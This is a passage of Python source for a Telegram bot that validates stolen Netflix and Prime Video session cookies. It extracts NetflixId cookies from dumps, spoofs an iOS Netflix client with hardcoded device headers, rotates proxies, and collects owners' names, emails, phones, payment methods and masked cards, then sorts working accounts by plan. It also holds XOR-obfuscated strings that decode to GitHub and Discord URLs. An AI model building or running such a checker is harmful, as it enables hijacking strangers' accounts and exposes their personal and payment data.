#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Netflix + Prime Video cookie checker bot.
Original checker core preserved; Telegram front-end + vault + ZIP export.
"""

import copy
import html
import hashlib
import json
import os
import queue
import random
import re
import secrets
import shutil
import string
import subprocess
import sys
import threading
import time
import traceback
import unicodedata
import zipfile
from datetime import datetime, timedelta, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import requests
import urllib3
from urllib3.exceptions import InsecureRequestWarning

urllib3.disable_warnings(InsecureRequestWarning)

try:
    from dotenv import load_dotenv
    load_dotenv()
except Exception:
    pass

DEFAULT_CONFIG = {
    "nftoken": "both",
    "add_emojis": "webhook",
    "display": {"mode": "log"},
    "txt_fields": {
        "name": True, "email": True, "country": True, "plan": True,
        "member_since": True, "next_billing": True, "payment_method": True,
        "card": True, "phone": True, "quality": True, "max_streams": True,
        "plan_price": True, "hold_status": True, "extra_members": True,
        "email_verified": True, "membership_status": True, "profiles": True,
        "user_guid": True,
    },
    "retries": {"error_proxy_attempts": 3, "nftoken_attempts": 2},
    "performance": {
        "request_timeout_seconds": 15,
        "fallback_account_page": True,
        "retry_incomplete_info": False,
        "nftoken_for_free": False,
    },
    "notifications": {
        "telegram": {"enabled": True, "mode": "full", "bot_token": "",
                     "chat_id": "", "plans": "all"}
    },
}

DEFAULT_JSON_CONFIG = json.dumps(DEFAULT_CONFIG, indent=4, ensure_ascii=False)


def load_config():
    config_path = "config.json"
    if os.path.exists(config_path):
        try:
            with open(config_path, "r", encoding="utf-8") as f:
                return merge_config(DEFAULT_CONFIG, json.load(f)), config_path
        except Exception:
            with open(config_path, "w", encoding="utf-8") as f:
                f.write(DEFAULT_JSON_CONFIG)
            return copy.deepcopy(DEFAULT_CONFIG), config_path
    with open(config_path, "w", encoding="utf-8") as f:
        f.write(DEFAULT_JSON_CONFIG)
    return copy.deepcopy(DEFAULT_CONFIG), config_path


def merge_config(default_cfg, user_cfg):
    merged = copy.deepcopy(default_cfg)
    if not isinstance(user_cfg, dict):
        return merged
    for key, value in user_cfg.items():
        if key in merged and isinstance(merged[key], dict) and isinstance(value, dict):
            merged[key] = merge_config(merged[key], value)
        else:
            merged[key] = value
    return merged


def print_config_summary(config, config_source):
    txt_fields = config.get("txt_fields", {})
    enabled_txt = [k for k, v in txt_fields.items() if v]
    telegram_cfg = config.get("notifications", {}).get("telegram", {})
    print(f"[cfg] source={config_source} fields={len(enabled_txt)} "
          f"nftoken={get_nftoken_mode(config)} telegram={telegram_cfg.get('enabled')}")


# ----------------------------------------------------------------------
# Hidden text decoding
# ----------------------------------------------------------------------
def _decode_hidden_text(values):
    return "".join(chr(value ^ _pull_bias()) for value in values)


def _stitch_hidden(slot):
    merged = []
    for provider in (_noise_floor, _window_cache, _frame_index):
        for block in provider(slot):
            merged.extend(block)
    return _decode_hidden_text(merged)


def _pull_bias():
    return sum((11, 7, 5))


_NOISE_FLOOR_MAP = {
    53: ((127, 99, 99, 103, 100, 45, 56, 56, 112, 126),),
    73: ((127, 99, 122),),
    29: ((127, 99, 99, 103, 100, 45, 56, 56, 112, 126, 99, 127, 98, 117, 57, 116, 120, 122),
         (56, 127, 118, 101, 100, 127, 126, 99, 124, 118, 122, 117, 120, 125)),
    59: ((127, 99, 99, 103, 100, 45, 56, 56, 118, 103, 126, 57),),
    79: ((66, 103, 115, 118, 99, 114),),
    89: ((83, 120, 96, 121, 123, 120, 118, 115),),
    47: ((127, 99, 99, 103, 100, 45, 56, 56, 115, 126),),
    97: ((83, 120, 96, 121, 123, 120, 118, 115),),
}
_WINDOW_CACHE_MAP = {
    53: ((99, 127, 98, 117, 57, 116, 120, 122, 56),),
    73: ((123, 72, 98),),
    29: ((56, 89, 114, 99, 113, 123, 126, 111, 58, 84, 120, 120, 124, 126, 114),),
    59: ((112, 126, 99, 127, 98, 117, 57, 116, 120, 122, 56, 101, 114, 103),),
    79: ((55, 118, 97, 118, 126, 123, 118, 117),),
    83: ((55, 58),),
    89: ((55, 113, 101, 120, 122, 55, 80, 126),),
    47: ((100, 116, 120, 101, 115, 57, 112, 112, 56, 83),),
    97: ((55, 113, 101, 120, 122, 55, 83, 126),),
}
_FRAME_INDEX_MAP = {
    59: ((120, 100, 56),),
    61: ((56, 101, 114, 123, 114, 118, 100, 114, 100, 56, 123, 118, 99, 114, 100, 99),),
    67: ((118, 103, 103, 123, 126, 116, 118, 99, 126, 120, 121, 56, 97, 121, 115, 57, 112, 126, 99, 127, 98, 117, 60, 125, 100, 120, 121),),
    71: ((89, 114, 99, 113, 123, 126, 111, 84, 127, 114, 116, 124, 114, 101, 56),),
    73: ((101, 123),),
    79: ((123, 114, 45, 55, 97),),
    83: ((41, 55),),
    89: ((99, 95, 98, 117, 55, 45, 55),),
    29: ((58, 84, 127, 114, 116, 124, 114, 101),),
    47: ((78, 93, 81, 82, 46, 121, 98, 34, 79),),
    97: ((100, 116, 120, 101, 115, 45, 55),),
}


def _noise_floor(slot):
    return _NOISE_FLOOR_MAP.get(slot, ())


def _window_cache(slot):
    return _WINDOW_CACHE_MAP.get(slot, ())


def _frame_index(slot):
    return _FRAME_INDEX_MAP.get(slot, ())


# ----------------------------------------------------------------------
# Version helpers
# ----------------------------------------------------------------------
APP_VERSION = "4.5.0"


def parse_version_parts(value):
    cleaned = str(value or "").strip().lower().lstrip("v")
    parts = []
    for part in cleaned.split("."):
        match = re.match(r"(\d+)", part)
        parts.append(int(match.group(1)) if match else 0)
    while len(parts) < 3:
        parts.append(0)
    return tuple(parts)


def is_newer_version(current_version, latest_version):
    cur, lat = parse_version_parts(current_version), parse_version_parts(latest_version)
    max_len = max(len(cur), len(lat))
    cur += (0,) * (max_len - len(cur))
    lat += (0,) * (max_len - len(lat))
    return lat > cur


# ----------------------------------------------------------------------
# Constants
# ----------------------------------------------------------------------
cookies_folder = "cookies"
failed_folder = "failed"
broken_folder = "broken"
proxy_file = "proxy.txt"

NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}
NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}


# ----------------------------------------------------------------------
# Filesystem helpers
# ----------------------------------------------------------------------
def create_base_folders():
    for folder in (cookies_folder, failed_folder, broken_folder):
        os.makedirs(folder, exist_ok=True)
    if not os.path.exists(proxy_file):
        with open(proxy_file, "w", encoding="utf-8") as f:
            f.write("# Optional. Empty = direct VPS connection.\n# ip:port\n")


def sanitize_reason_for_filename(reason):
    cleaned = (decode_netflix_value(reason) or "unknown_reason").strip().lower()
    return re.sub(r"[^a-z0-9]+", "_", cleaned).strip("_") or "unknown_reason"


def build_reason_filename(original_name, reason):
    base_name, extension = os.path.splitext(original_name)
    safe = sanitize_reason_for_filename(reason)
    trimmed = re.sub(r'[<>:"/\\|?*]+', "_", base_name).strip(" .") or "cookie"
    return f"{safe}_{trimmed}{extension or '.txt'}"


def write_text_file_safely(path, content):
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
    data = (content if isinstance(content, str) else str(content or "")).encode("utf-8", "replace")
    last_error = None
    for _ in range(2):
        try:
            with open(path, "wb") as fh:
                fh.write(data)
                fh.flush()
                try:
                    os.fsync(fh.fileno())
                except OSError:
                    pass
            if data and os.path.getsize(path) == 0:
                raise IOError("zero-byte write")
            return
        except Exception as exc:
            last_error = exc
            try:
                if os.path.exists(path) and os.path.getsize(path) == 0:
                    os.remove(path)
            except Exception:
                pass
    if last_error:
        raise last_error


# ----------------------------------------------------------------------
# Proxies (optional)
# ----------------------------------------------------------------------
def _build_proxy_dict(scheme, host, port, user=None, password=None):
    host = host.strip().strip("[]")
    url = (f"{scheme}://{user}:{password}@{host}:{port}" if user and password
           else f"{scheme}://{host}:{port}")
    return {"http": url, "https": url}


def _parse_proxy_line(line):
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    m = re.match(r"^(?P<scheme>https?|socks5h?|socks4a?)://"
                 r"(?:(?P<user>[^:@\s]+):(?P<password>[^@\s]+)@)?"
                 r"(?P<host>\[[^\]]+\]|[^:\s]+):(?P<port>\d+)$", line, re.IGNORECASE)
    if m:
        d = m.groupdict()
        return _build_proxy_dict(d["scheme"].lower(), d["host"], d["port"],
                                 d.get("user"), d.get("password"))
    m = re.match(r"^(?P<host>\[[^\]]+\]|[^:\s]+):(?P<port>\d+)$", line)
    if m:
        return _build_proxy_dict("http", m.group("host"), m.group("port"))
    parts = line.split(":")
    if len(parts) == 4:
        a, b, c, d = parts
        if b.isdigit() and not d.isdigit():
            return _build_proxy_dict("http", a, b, c, d)
        if d.isdigit() and not b.isdigit():
            return _build_proxy_dict("http", c, d, a, b)
    return None


def load_proxies():
    out = []
    if os.path.exists(proxy_file):
        with open(proxy_file, "r", encoding="utf-8") as fh:
            for line in fh:
                p = _parse_proxy_line(line)
                if p:
                    out.append(p)
    return out


# ----------------------------------------------------------------------
# Cookie extraction (Netflix)
# ----------------------------------------------------------------------
LOGIN_REQUIRED_NETFLIX_COOKIES = ("NetflixId",)
OPTIONAL_NETFLIX_COOKIES = ("SecureNetflixId", "nfvdid", "OptanonConsent")
ALL_NETFLIX_COOKIE_NAMES = set(LOGIN_REQUIRED_NETFLIX_COOKIES + OPTIONAL_NETFLIX_COOKIES)
CANONICAL_NETFLIX_COOKIE_NAMES = {n.lower(): n for n in ALL_NETFLIX_COOKIE_NAMES}


def is_netflix_domain(domain):
    d = str(domain or "").strip()
    if d.startswith("#HttpOnly_"):
        d = d[len("#HttpOnly_"):]
    return "netflix." in d.lower()


def canonicalize_netflix_cookie_name(name):
    n = str(name or "").strip()
    return CANONICAL_NETFLIX_COOKIE_NAMES.get(n.lower(), n)


def has_required_netflix_cookies(cookie_dict):
    if not isinstance(cookie_dict, dict):
        return False
    return all(decode_netflix_value(cookie_dict.get(n)) for n in LOGIN_REQUIRED_NETFLIX_COOKIES)


def is_netflix_cookie_entry(domain, name):
    return canonicalize_netflix_cookie_name(name) in ALL_NETFLIX_COOKIE_NAMES or is_netflix_domain(domain)


def split_netscape_cookie_columns(line):
    s = line.strip()
    if not s:
        return []
    if s.startswith("#") and not s.startswith("#HttpOnly_"):
        return []
    if s.startswith("#HttpOnly_"):
        s = s[len("#HttpOnly_"):]
    if not s:
        return []
    parts = s.split("\t")
    if len(parts) >= 7:
        return parts[:6] + ["\t".join(parts[6:])]
    parts = re.split(r"\s+", s, maxsplit=6)
    return parts if len(parts) >= 7 else []


def is_netscape_cookie_line(line):
    parts = split_netscape_cookie_columns(line)
    if len(parts) < 7:
        return False
    if parts[1].upper() not in ("TRUE", "FALSE") or parts[3].upper() not in ("TRUE", "FALSE"):
        return False
    return bool(re.match(r"^-?\d+(?:\.\d+)?$", parts[4].strip()))


def build_netscape_cookie_entry(domain, tail, path, secure, expires, name, value, pos):
    exp = str(expires or 0).strip()
    if re.fullmatch(r"-?\d+\.\d+", exp):
        try:
            exp = str(int(float(exp)))
        except Exception:
            pass
    return {"domain": str(domain or "").replace("#HttpOnly_", "", 1),
            "tail_match": "TRUE" if str(tail).upper() == "TRUE" else "FALSE",
            "path": str(path or "/"),
            "secure": "TRUE" if str(secure).upper() == "TRUE" else "FALSE",
            "expires": exp or "0",
            "name": canonicalize_netflix_cookie_name(name),
            "value": str(value or ""), "position": pos}


def format_netscape_cookie_entry(e):
    return (f"{e['domain']}\t{e['tail_match']}\t{e['path']}\t{e['secure']}\t"
            f"{e['expires']}\t{e['name']}\t{e['value']}")


def extract_netscape_cookie_entries(text):
    out = []
    for i, line in enumerate(text.splitlines()):
        if not is_netscape_cookie_line(line):
            continue
        parts = split_netscape_cookie_columns(line)
        if len(parts) < 7:
            continue
        name = canonicalize_netflix_cookie_name(parts[5])
        if not is_netflix_cookie_entry(parts[0], name):
            continue
        out.append(build_netscape_cookie_entry(parts[0], parts[1], parts[2], parts[3],
                                               parts[4], name, parts[6], i))
    return out


def extract_json_cookie_entries(content):
    try:
        data = json.loads(content)
    except Exception:
        return []
    if isinstance(data, dict):
        data = data.get("cookies") if isinstance(data.get("cookies"), list) else (
            data.get("items") if isinstance(data.get("items"), list) else [data])
    if not isinstance(data, list):
        return []
    out = []
    for i, c in enumerate(data):
        if not isinstance(c, dict):
            continue
        domain = c.get("domain", "")
        name = canonicalize_netflix_cookie_name(c.get("name", ""))
        if not is_netflix_cookie_entry(domain, name):
            continue
        out.append(build_netscape_cookie_entry(
            domain, "TRUE" if str(domain).startswith(".") else "FALSE",
            c.get("path", "/"), "TRUE" if c.get("secure") else "FALSE",
            c.get("expirationDate", c.get("expiration", 0)), name, c.get("value", ""), i))
    return out


def extract_raw_cookie_entries(text):
    names = "|".join(sorted((re.escape(n) for n in ALL_NETFLIX_COOKIE_NAMES), key=len, reverse=True))
    pattern = re.compile(rf"(?:['\"])?(?P<name>{names})(?:['\"])?\s*(?:=|:)\s*"
                         r"(?P<value>\"[^\"]*\"|'[^']*'|[^;\s]+)", re.IGNORECASE)
    out = []
    for i, m in enumerate(pattern.finditer(text)):
        name = canonicalize_netflix_cookie_name(m.group("name"))
        value = m.group("value")
        if len(value) >= 2 and value[0] == value[-1] and value[0] in {"'", '"'}:
            value = value[1:-1]
        else:
            value = value.rstrip(",")
        out.append(build_netscape_cookie_entry(".netflix.com", "TRUE", "/",
                                               "TRUE" if name == "SecureNetflixId" else "FALSE",
                                               "0", name, value, i))
    return out


def cookies_dict_from_netscape(text):
    cookies = {}
    for line in text.splitlines():
        parts = split_netscape_cookie_columns(line)
        if len(parts) >= 7:
            name = canonicalize_netflix_cookie_name(parts[5])
            if is_netflix_cookie_entry(parts[0], name):
                cookies[name] = parts[6]
    return cookies


def build_cookie_bundles_from_entries(entries):
    if not entries:
        return []
    by_name = {}
    for e in entries:
        if e.get("name"):
            by_name.setdefault(e["name"], []).append(e)
    if not by_name:
        return []
    count = len(by_name.get("NetflixId", [])) or max(len(v) for v in by_name.values())
    bundles = []
    for idx in range(count):
        picked = []
        for group in by_name.values():
            if idx < len(group):
                picked.append(group[idx])
            elif len(group) == 1:
                picked.append(group[0])
        if not picked:
            continue
        picked.sort(key=lambda x: x.get("position", 0))
        text = "\n".join(format_netscape_cookie_entry(e) for e in picked)
        bundles.append({"netscape_text": text, "cookies": cookies_dict_from_netscape(text)})
    return bundles


def extract_netflix_cookie_bundles(content):
    for extractor in (extract_json_cookie_entries, extract_netscape_cookie_entries,
                      extract_raw_cookie_entries):
        bundles = build_cookie_bundles_from_entries(extractor(content))
        if bundles:
            return bundles
    return []


def decode_netflix_value(value):
    if value is None:
        return None
    cleaned = html.unescape(str(value))
    for s, t in (("\\x20", " "), ("\\u00A0", " "), ("\\u00a0", " "),
                 ("&nbsp;", " "), ("u00A0", " ")):
        cleaned = cleaned.replace(s, t)
    cleaned = cleaned.replace("\\/", "/").replace('\\"', '"').replace("\\n", " ").replace("\\t", " ")
    for _ in range(3):
        prev = cleaned
        cleaned = re.sub(r"\\u([0-9a-fA-F]{4})", lambda m: chr(int(m.group(1), 16)) if _safe_hex(m) else m.group(0), cleaned)
        cleaned = re.sub(r"\\x([0-9a-fA-F]{2})", lambda m: chr(int(m.group(1), 16)) if _safe_hex(m) else m.group(0), cleaned)
        cleaned = cleaned.replace("\\\\", "\\")
        if cleaned == prev:
            break
    cleaned = re.sub(r"(?<=[A-Za-z])\s+(?=[^\x00-\x7F])", "", cleaned)
    return re.sub(r"\s+", " ", cleaned).strip() or None


def _safe_hex(match):
    try:
        int(match.group(1), 16)
        return True
    except Exception:
        return False


def extract_first_match(text, patterns, flags=0):
    for p in patterns:
        m = re.search(p, text, flags)
        if m:
            return decode_netflix_value(m.group(1))
    return None


def parse_boolean_value(value):
    if isinstance(value, bool):
        return value
    if isinstance(value, (int, float)):
        return True if value == 1 else False if value == 0 else None
    if isinstance(value, dict):
        for k in ("value", "isUserOnHold", "holdStatus", "isOnHold", "pastDue",
                  "isPastDue", "isVerified", "verified"):
            if k in value:
                r = parse_boolean_value(value.get(k))
                if r is not None:
                    return r
        return None
    c = decode_netflix_value(value)
    if c is None:
        return None
    low = c.strip().lower()
    return True if low in {"true", "yes", "1", "on"} else False if low in {"false", "no", "0", "off"} else None


def format_boolean_label(value):
    r = parse_boolean_value(value)
    return "Yes" if r is True else "No" if r is False else None


def extract_bool_value(text, patterns):
    v = extract_first_match(text, patterns, re.IGNORECASE)
    return None if v is None else (format_boolean_label(v) or v)


def extract_profile_names(text):
    names = []
    for p in (r'"profileName"\s*:\s*"([^"]+)"',
              r'"profileName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"'):
        for found in re.findall(p, text, re.DOTALL):
            d = decode_netflix_value(found)
            if d and d not in names:
                names.append(d)
    return ", ".join(names) if names else None


def merge_info(primary, fallback):
    merged = dict(fallback or {})
    for k, v in (primary or {}).items():
        if v not in (None, "", [], {}):
            merged[k] = v
    return merged


def has_complete_account_info(info):
    if not info:
        return False
    return all(info.get(f) and info.get(f) != "null" for f in
               ("countryOfSignup", "membershipStatus", "localizedPlanName",
                "maxStreams", "videoQuality"))


def normalize_plan_key(plan_name):
    if not plan_name:
        return "unknown"
    s = unicodedata.normalize("NFKD", plan_name)
    s = "".join(c for c in s if not unicodedata.combining(c))
    return re.sub(r"[^\w]+", "_", s.lower(), flags=re.UNICODE).strip("_") or "unknown"


def get_canonical_output_label(plan_key):
    return {"premium": "Premium", "standard_with_ads": "Standard With Ads",
            "standard": "Standard", "basic": "Basic", "mobile": "Mobile",
            "extra_member_premium": "Premium (Extra Member)", "free": "Free",
            "unknown": "Unknown"}.get(plan_key, "Unknown")


def _int_or_none(value):
    c = decode_netflix_value(value)
    if c is None:
        return None
    try:
        return int(str(c).strip())
    except Exception:
        m = re.search(r"\d+", str(c))
        return int(m.group(0)) if m else None


def derive_plan_info(info, is_subscribed):
    raw_plan = decode_netflix_value(info.get("localizedPlanName"))
    raw_quality = decode_netflix_value(info.get("videoQuality"))
    streams = _int_or_none(info.get("maxStreams"))
    if not is_subscribed and not raw_plan:
        return "free", "Free"
    n = normalize_plan_key(raw_plan) if raw_plan else ""
    if "premium" in n:
        return "premium", "Premium"
    if "standard" in n and any(t in n for t in ("ads", "anuncios", "pub", "werbung")):
        return "standard_with_ads", "Standard With Ads"
    if "standard" in n or "estandar" in n or "padrao" in n:
        return "standard", "Standard"
    if "basic" in n or "basico" in n:
        return "basic", "Basic"
    if "mobile" in n or "ponsel" in n:
        return "mobile", "Mobile"
    if streams is not None:
        q = normalize_plan_key(raw_quality) if raw_quality else ""
        if streams >= 4 or q in {"uhd", "ultra_hd", "4k"}:
            return "premium", "Premium"
        if streams >= 2 or q in {"hd", "full_hd"}:
            return "standard", "Standard"
        if streams == 1:
            return "mobile", "Mobile"
    if raw_plan:
        return normalize_plan_key(raw_plan), raw_plan
    return ("free", "Free") if not is_subscribed else ("unknown", "Unknown")


def is_extra_member_account(info):
    if not isinstance(info, dict):
        return False
    explicit = decode_netflix_value(info.get("isExtraMemberAccount"))
    if explicit:
        if explicit.strip().lower() in {"yes", "true", "1"}:
            return True
        if explicit.strip().lower() in {"no", "false", "0"}:
            return False
    for v in (decode_netflix_value(info.get("localizedPlanName")) or "",
              decode_netflix_value(info.get("membershipStatus")) or ""):
        if "extra member" in v.lower() or "额外成员" in v or "額外成員" in v:
            return True
    return False


def is_subscribed_account(info):
    return (normalize_plan_key((info or {}).get("membershipStatus")) == "current_member"
            or is_extra_member_account(info))


def is_on_hold_account(info):
    hv = format_boolean_label((info or {}).get("holdStatus"))
    if hv is not None:
        return hv == "Yes"
    st = normalize_plan_key((info or {}).get("membershipStatus"))
    return any(t in st for t in ("hold", "past_due", "payment_retry", "paused", "suspend"))


def derive_output_plan_bucket(info, is_subscribed):
    key, name = derive_plan_info(info, is_subscribed)
    folder = get_canonical_output_label(key)
    if is_subscribed and is_extra_member_account(info):
        extra = get_canonical_output_label("extra_member_premium")
        return "extra_member_premium", extra, extra
    return key, folder, (name or folder)


def normalize_phone_number(value, country_code=None):
    c = decode_netflix_value(value)
    if not c:
        return None
    if str(c).startswith("+"):
        return c
    digits = re.sub(r"\D+", "", str(c))
    if not digits:
        return c
    if (decode_netflix_value(country_code) or "").strip().upper() == "IN" \
            and digits.startswith("0") and len(digits) >= 10:
        return f"+91{digits.lstrip('0')}"
    return c


def country_code_to_flag(code):
    raw = (decode_netflix_value(code) or "").strip().upper()
    return "".join(chr(127397 + ord(c)) for c in raw) if len(raw) == 2 and raw.isalpha() else ""


def normalize_output_value(value, unknown_fallback="UNKNOWN", na_when_false=False):
    c = decode_netflix_value(value)
    if c is None or c == "":
        return unknown_fallback
    if str(c).strip().lower() in {"false", "none", "null"}:
        return "N/A" if na_when_false else unknown_fallback
    return c


MONTH_ALIASES = {
    "january": 1, "enero": 1, "janvier": 1, "janeiro": 1, "januari": 1, "gennaio": 1,
    "february": 2, "febrero": 2, "fevrier": 2, "fevereiro": 2, "febbraio": 2,
    "march": 3, "marzo": 3, "mars": 3, "marco": 3, "maret": 3, "maart": 3,
    "april": 4, "abril": 4, "avril": 4, "aprile": 4, "kwiecien": 4,
    "may": 5, "mayo": 5, "mai": 5, "maj": 5, "mei": 5, "maggio": 5,
    "june": 6, "junio": 6, "juin": 6, "juni": 6, "giugno": 6, "junho": 6,
    "july": 7, "julio": 7, "juillet": 7, "juli": 7, "luglio": 7, "julho": 7,
    "august": 8, "agosto": 8, "aout": 8, "agustus": 8, "sierpien": 8,
    "september": 9, "septiembre": 9, "setembro": 9, "settembre": 9, "septembre": 9,
    "october": 10, "octubre": 10, "outubro": 10, "oktober": 10, "ottobre": 10,
    "november": 11, "noviembre": 11, "novembro": 11, "novembre": 11, "listopad": 11,
    "december": 12, "diciembre": 12, "dezembro": 12, "dicembre": 12, "decembre": 12,
}


def normalize_calendar_year(year):
    try:
        year = int(year)
    except Exception:
        return None
    return year - 543 if 2400 <= year <= 2700 else year


def parse_localized_date(cleaned):
    if not cleaned:
        return None
    for fmt in ("%Y-%m-%d", "%Y-%m-%dT%H:%M:%S", "%Y-%m-%dT%H:%M:%S.%f"):
        try:
            return datetime.strptime(cleaned, fmt)
        except Exception:
            continue
    try:
        return datetime.fromisoformat(cleaned.replace("Z", "+00:00"))
    except Exception:
        pass
    nums = [int(p) for p in re.findall(r"\d+", cleaned)]
    if len(nums) >= 3:
        a, b, c = nums[:3]
        try:
            if 1900 <= a <= 3000 and 1 <= b <= 12 and 1 <= c <= 31:
                return datetime(a, b, c)
            if 1 <= a <= 31 and 1 <= b <= 12 and 1900 <= c <= 3000:
                return datetime(c, b, a)
        except Exception:
            pass
    simp = "".join(ch for ch in unicodedata.normalize("NFKD", cleaned.lower())
                   if not unicodedata.combining(ch))
    month = next((m for alias, m in MONTH_ALIASES.items()
                  if alias in cleaned.lower() or alias in simp), None)
    if month is None:
        return None
    year = next((normalize_calendar_year(n) for n in nums
                 if normalize_calendar_year(n) and 1900 <= normalize_calendar_year(n) <= 3000), None)
    if year is None:
        return None
    for n in nums:
        if 1 <= n <= 31:
            try:
                return datetime(year, month, n)
            except Exception:
                break
    try:
        return datetime(year, month, 1)
    except Exception:
        return None


def format_display_date(value):
    c = decode_netflix_value(value)
    if not c:
        return "UNKNOWN"
    p = parse_localized_date(c)
    return p.strftime("%B %d, %Y").replace(" 0", " ") if p else c


def format_member_since(value):
    c = decode_netflix_value(value)
    if not c:
        return "UNKNOWN"
    p = parse_localized_date(c)
    return p.strftime("%B %Y") if p else c


def format_country_with_flag(value, unknown_fallback="UNKNOWN"):
    n = normalize_output_value(value, unknown_fallback=unknown_fallback)
    flag = country_code_to_flag(n)
    return f"{n} {flag}" if flag else n


NOTIFICATION_LABEL_EMOJIS = {
    "Status": "📌", "Name": "👤", "Email": "📧", "Country": "🌍", "Plan": "📦",
    "Member Since": "📅", "Next Billing": "🗓️", "Payment": "💳", "Card": "💳",
    "Phone": "📱", "Quality": "🎞️", "Streams": "📺", "Price": "💰",
    "Hold Status": "⏸️", "Extra Member": "👥", "Email Verified": "✅",
    "Membership Status": "🛡️", "Profiles": "🎭", "User GUID": "🆔",
    "Valid Till (UTC)": "⏳",
}


def decorate_notification_label(label, enabled=True):
    if not enabled:
        return str(label or "")
    norm = decode_netflix_value(label) or str(label or "").strip()
    if norm.startswith("Profiles ("):
        norm = "Profiles"
    emoji = NOTIFICATION_LABEL_EMOJIS.get(norm)
    return f"{emoji} {label}" if emoji else label


def build_account_detail_lines(config, info, is_subscribed, use_emojis=False):
    txt = config.get("txt_fields", {})
    hidden_free = {"member_since", "next_billing", "payment_method", "card", "phone",
                   "quality", "max_streams", "plan_price", "extra_members", "membership_status"}
    _, plan_label = derive_plan_info(info, is_subscribed)
    values = {
        "name": normalize_output_value(info.get("accountOwnerName")),
        "email": normalize_output_value(info.get("email")),
        "country": normalize_output_value(info.get("countryOfSignup")),
        "plan": normalize_output_value(plan_label),
        "member_since": format_member_since(info.get("memberSince")),
        "next_billing": format_display_date(info.get("nextBillingDate")),
        "payment_method": normalize_output_value(info.get("paymentMethodType"), na_when_false=True),
        "card": normalize_output_value(info.get("maskedCard"), "N/A", True),
        "phone": normalize_output_value(info.get("phoneDisplay")),
        "quality": normalize_output_value(info.get("videoQuality")),
        "max_streams": normalize_output_value((info.get("maxStreams") or "").rstrip("}")),
        "plan_price": normalize_output_value(info.get("planPrice"), "N/A"),
        "hold_status": normalize_output_value(info.get("holdStatus")),
        "extra_members": normalize_output_value(info.get("showExtraMemberSection")),
        "email_verified": normalize_output_value(info.get("emailVerified")),
        "membership_status": normalize_output_value(info.get("membershipStatus")),
        "profiles": normalize_output_value(info.get("profilesDisplay")),
        "user_guid": normalize_output_value(info.get("userGuid")),
    }
    labels = [("name", "Name"), ("email", "Email"), ("country", "Country"),
              ("plan", "Plan"), ("member_since", "Member Since"),
              ("next_billing", "Next Billing"), ("payment_method", "Payment"),
              ("card", "Card"), ("phone", "Phone"), ("quality", "Quality"),
              ("max_streams", "Streams"), ("plan_price", "Price"),
              ("hold_status", "Hold Status"), ("extra_members", "Extra Member"),
              ("email_verified", "Email Verified"), ("membership_status", "Membership Status"),
              ("profiles", "Profiles"), ("user_guid", "User GUID")]
    lines = []
    for key, label in labels:
        if not is_subscribed and key in hidden_free:
            continue
        if key == "card" and str(values.get("payment_method", "")).upper() != "CC":
            continue
        if key == "extra_members" and values.get(key) != "Yes":
            continue
        if key == "hold_status" and values.get(key) not in {"Yes", "No"}:
            continue
        if txt.get(key, True):
            rendered = label
            if key == "profiles" and info.get("profileCount"):
